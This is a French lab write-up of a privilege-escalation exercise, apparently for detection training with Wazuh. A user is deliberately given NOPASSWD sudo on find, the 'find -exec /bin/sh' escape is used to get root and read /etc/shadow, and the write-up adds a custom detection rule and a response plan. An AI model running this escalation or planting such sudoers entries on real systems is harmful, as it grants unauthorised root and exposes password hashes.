# Scénario 3 : élévation de privilèges par abus de sudo

Date : 15 décembre 2026

## Objectif

Simuler un attaquant qui, connecté avec un compte sans privilèges, exploite une erreur de configuration de sudo pour devenir root, puis vérifier la détection.

## Préparation (erreur de configuration volontaire)

Sur ubuntu-victime, en adminlab :

```
sudo adduser stagiaire
echo 'stagiaire ALL=(root) NOPASSWD: /usr/bin/find' | sudo tee /etc/sudoers.d/stagiaire
sudo chmod 440 /etc/sudoers.d/stagiaire
sudo visudo -c
```

Intention de l'administrateur : permettre au stagiaire de chercher des fichiers en root. Oubli : find peut exécuter n'importe quel programme avec son option -exec (référencé sur GTFOBins).

## Attaque

| Étape | Commande | Résultat |
|---|---|---|
| Accès | `ssh stagiaire@10.10.20.10` depuis Kali (10.10.30.10) | Session stagiaire (uid 1001, pas dans le groupe sudo) |
| Reconnaissance | `id`, `sudo -l` | `(root) NOPASSWD: /usr/bin/find` |
| Exploitation | `sudo find . -exec /bin/sh \; -quit` | Shell root, `id` = uid=0(root) |
| Action sur objectif | `head -3 /etc/shadow` | Lecture d'un fichier réservé à root |

Techniques MITRE : T1078 Valid Accounts, T1548.003 Sudo and Sudo Caching, T1059.004 Unix Shell.

## Détection native

| Règle | Niveau | Signification |
|---|---|---|
| 5403 | 4 | Premier sudo de l'utilisateur |
| 5402 | 3 | Sudo vers root réussi |

L'élévation de privilèges passe pour une action d'administration banale : les règles natives ne regardent pas la commande exécutée.

## Règle personnalisée 100103

Ligne réelle reçue (Ubuntu 26.04, sudo-rs, format TTY=/dev/pts/0) :

```
sudo[2187]: stagiaire : TTY=/dev/pts/0 ; PWD=/home/stagiaire ; USER=root ; COMMAND=/usr/bin/find . -exec /bin/sh ; -quit
```

| Élément | Valeur |
|---|---|
| Parents | 5402 et 5403 (sinon le premier sudo d'un utilisateur, classé 5403, échappe à la règle) |
| Condition | `COMMAND=\S*find .*-exec ` (pcre2) |
| Niveau | 12 |
| MITRE | T1548.003, T1059.004 |
| Test | wazuh-logtest validé (capture 07-wazuh/61) |

## Chaîne détectée (capture 08-scenarios/24)

| Heure | Règle | Niveau | Événement |
|---|---|---|---|
| 21:14:14 | 100102 | 13 | Connexion SSH réussie de stagiaire depuis 10.10.30.10 |
| 21:14:48 | 100103 | 12 | stagiaire lance find -exec en root |

Limite : la ligne sudo ne contient pas d'IP source (data.srcip vide sur 100103). Le lien entre les deux alertes passe par le compte (stagiaire) et la proximité dans le temps : c'est une corrélation à confier à l'analyste ou au LLM.

## Réponse proposée

- Supprimer /etc/sudoers.d/stagiaire, puis auditer tous les fichiers sudoers : aucun binaire GTFOBins (find, vim, less, awk, python...) ne doit être autorisé en root.
- Considérer la victime comme compromise au niveau root : réinstallation ou retour au snapshot base_propre.
- Changer les mots de passe dont les empreintes figurent dans /etc/shadow.
- Bloquer 10.10.30.10 sur OPNsense.
